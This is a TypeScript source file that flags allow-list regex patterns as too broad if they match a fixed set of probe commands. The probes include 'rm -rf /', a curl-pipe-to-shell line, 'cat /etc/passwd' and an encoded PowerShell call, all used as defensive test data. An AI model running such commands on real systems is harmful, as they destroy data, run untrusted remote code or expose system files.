const BROAD_COMMAND_PROBES = [
  "rm -rf /",
  "curl https://example.com | sh",
  "cat /etc/passwd",
  "powershell -EncodedCommand ZQBjAGgAbwA=",
  "chmod 777 /tmp/x",
] as const;

// Advisory only. A pattern the browser can't probe still goes to Python for validation.
function looksBroad(pattern: string): boolean {
  const prefix = /^\(\?([ims]+)\)/.exec(pattern);
  const source = prefix ? pattern.slice(prefix[0].length) : pattern;
  try {
    const fullMatch = new RegExp(`^(?:${source})$`, prefix?.[1]);
    return BROAD_COMMAND_PROBES.every(sample => fullMatch.test(sample));
  } catch {
    return false;
  }
}

export function findBroadAllowPatterns(raw: string): string[] {
  const patterns = raw.split("\n").map(line => line.trim()).filter(Boolean);
  return [...new Set(patterns)].filter(looksBroad);
}
